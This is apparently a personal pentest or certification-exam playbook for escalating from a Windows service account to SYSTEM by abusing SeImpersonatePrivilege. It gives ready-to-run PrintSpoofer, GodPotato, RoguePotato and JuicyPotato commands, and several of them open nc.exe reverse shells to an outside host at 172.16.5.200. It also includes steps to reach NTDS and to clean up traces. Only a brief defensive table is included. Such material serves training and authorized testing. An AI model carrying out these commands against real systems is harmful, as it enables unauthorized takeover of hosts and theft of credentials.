# 🎭 11_SeImpersonate
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** You have a shell as a service account (e.g., `IIS APPPOOL`, `NT AUTHORITY\NETWORK SERVICE`) with `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege`.
>
> **FLOW:** CHECK PRIVS → IDENTIFY OS BUILD → CHOOSE "POTATO" VARIANT → EXECUTE → VERIFY SYSTEM
>
> **PRIMARY CHECKS:** `whoami /priv`, `systeminfo`, `PrintSpoofer`, `GodPotato`, `JuicyPotato`
>
> **GOAL:** Escalate from a low-privileged service account to `NT AUTHORITY\SYSTEM` via NTLM token impersonation/reflection.

---

## 🎯 OBJECTIVE

Exploit the ability of a process to impersonate a security token. By tricking the system into authenticating to a controlled listener, you can steal the `SYSTEM` token and spawn a new process with elevated privileges.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# Check privileges
whoami /priv

# Automated enumeration
.\winPEAS.exe quiet cmd
```

## Manual

### Privilege & OS Verification

```cmd
# Check for specific privileges
whoami /priv | findstr /i "SeImpersonate SeAssignPrimaryToken"

# Check OS Build (Critical for tool selection)
systeminfo | findstr /i "OS Name OS Version"
```

> [!CHECK]  
> **Look for:**
> - `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege` set to **Enabled**.
> - **OS Build:** 
>   - `< 1809` (Windows 10 / Server 2016 and older) → `JuicyPotato`
>   - `>= 1809` (Windows 10 1809+ / Server 2019+) → `PrintSpoofer`, `RoguePotato`, or `GodPotato`
> - Print Spooler service status (`sc query spooler`).

---

# 🧭 02 — DECISION TREE

```text
                     SERVICE ACCOUNT SHELL
                          │
                          ▼
                 whoami /priv shows
              SeImpersonate / SeAssignPrimaryToken?
                          │
                         YES
                          │
                          ▼
                 Check OS Build
                    │           │
              Build < 1809   Build >= 1809
                    │           │
                    ▼           ▼
              JuicyPotato   PrintSpoofer / GodPotato
              (Requires      (No CLSID needed,
               valid CLSID)   more reliable)
                    │           │
                    ▼           ▼
              Execute Tool  Execute Tool
                    │           │
                    ▼           ▼
              Verify SYSTEM Verify SYSTEM
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — PrintSpoofer (Modern & Reliable)

> [!WHEN]  
> Windows 10 / Server 2019+ (Build >= 1809) and the Print Spooler service is running.

### CHECK

```cmd
sc query spooler
```

### EXPLOIT

```cmd
# Interactive SYSTEM shell in current console
PrintSpoofer.exe -i -c cmd

# Desktop SYSTEM process (useful for RDP sessions)
PrintSpoofer.exe -d -c cmd

# Reverse shell execution
PrintSpoofer.exe -c "C:\tools\nc.exe 172.16.5.200 <PORT> -e cmd.exe"
```

### VERIFY

```cmd
whoami
# Expected: nt authority\system
```

---

## Attack Vector 2 — GodPotato / RoguePotato (Modern Fallback)

> [!WHEN]  
> Windows 10 / Server 2019+ where `PrintSpoofer` is patched or fails, but `SeImpersonate` is still present.

### CHECK

```cmd
# GodPotato does not require Print Spooler, making it highly reliable
GodPotato.exe -cmd "C:\Windows\System32\cmd.exe /c whoami"
```

### EXPLOIT

```cmd
# GodPotato (Recommended for modern Windows)
GodPotato.exe -cmd "C:\tools\nc.exe 172.16.5.200 <PORT> -e cmd.exe"

# RoguePotato (Legacy modern, requires OXID resolver setup)
RoguePotato.exe -r 172.16.5.200 -e "C:\Windows\System32\cmd.exe" -l 9999
```

### NEXT

```text
Command executed as SYSTEM?
 ├── YES → Stabilize shell / Dump hashes
 └── NO  → Check AV/EDR blocking execution
```

---

## Attack Vector 3 — JuicyPotato (Legacy)

> [!WHEN]  
> Windows Server 2016 and older, or Windows 10 < Build 1809. Requires a valid, working CLSID for the target OS.

### CHECK

```cmd
# Find a valid CLSID for the target OS
# (Use online tables or GetCLSID.ps1)
```

### EXPLOIT

```cmd
# Basic privilege escalation
JuicyPotato.exe -l 1337 -p C:\Windows\System32\cmd.exe -a "/c whoami" -t * -c {4991D34B-80A1-4291-83B6-3328366B9097}

# Reverse shell example
JuicyPotato.exe -l 1337 -p C:\Windows\System32\cmd.exe -a "/c C:\tools\nc.exe 172.16.5.200 <PORT> -e cmd.exe" -t * -c "{CLSID}"

#working backup
.\JuicyPotato.exe -l 1337 -c "{e60687f7-01a1-40aa-86ac-db1cbf673334}" -p cmd.exe -a "/c powershell -ep bypass" -t *
```

> [!WARNING]  
> `JuicyPotato` is **not reliable** on Windows 10 1809+ or Server 2019+ due to architectural changes in COM. Use `PrintSpoofer` or `GodPotato` instead.

---

# 🧪 04 — VERIFICATION

After exploitation:

```cmd
# Confirm identity and privileges
whoami
whoami /priv
hostname

# Access high-value targets now available
type C:\Users\Administrator\Desktop\root.txt
dir C:\Windows\NTDS\
```

> [!SUCCESS]  
> Output confirms `nt authority\system`. You now have full control of the host.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove uploaded binaries and any persistence mechanisms created during the engagement.

### Action

```cmd
# Delete uploaded tools
del C:\tools\PrintSpoofer.exe
del C:\tools\nc.exe

# Remove persistence (if created)
net user attacker_user /delete
sc delete MyService
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
SEIMPERSONATE PRIVESC
│
├── whoami /priv (Check SeImpersonate)
├── systeminfo (Check OS Build)
├── Build < 1809 → JuicyPotato (Needs CLSID)
├── Build >= 1809 → PrintSpoofer / GodPotato
└── Execute → Verify SYSTEM
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check Privs|`whoami /priv \| findstr "SeImpersonate"`|
|Check OS|`systeminfo \| findstr "OS Version"`|
|PrintSpoofer (Interactive)|`PrintSpoofer.exe -i -c cmd`|
|PrintSpoofer (Reverse)|`PrintSpoofer.exe -c "nc.exe 172.16.5.25 <PORT> -e cmd"`|
|GodPotato|`GodPotato.exe -cmd "cmd.exe /c whoami"`|
|JuicyPotato|`JuicyPotato.exe -l 1337 -p cmd.exe -a "/c whoami" -t * -c {CLSID}`|
|Find CLSID|Search "JuicyPotato CLSID list" for target OS|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Potato Attacks|Process creation of known tools (PrintSpoofer.exe, etc.)|Remove `SeImpersonate` from service accounts|
|Token Manipulation|Event ID 4672 (Special privileges assigned to new logon)|Implement strict least-privilege principles|
|Network Reflection|Unusual local SMB/RPC traffic (e.g., 127.0.0.1 to 445)|Disable Print Spooler if not needed|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not the tool; it's the privilege.** `SeImpersonate` was designed for legitimate service delegation, but when assigned to a low-privileged account, it becomes a direct path to `SYSTEM`. Tool selection is entirely dictated by the OS build.

> [!TLDR]  
> **1. Check `whoami /priv` → 2. Check OS Build → 3. Pick Tool (GodPotato/PrintSpoofer > JuicyPotato) → 4. Execute → 5. Verify SYSTEM.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[🎖️ 03_Privileges]] · [[🔄 00_Shell_Workflow]]
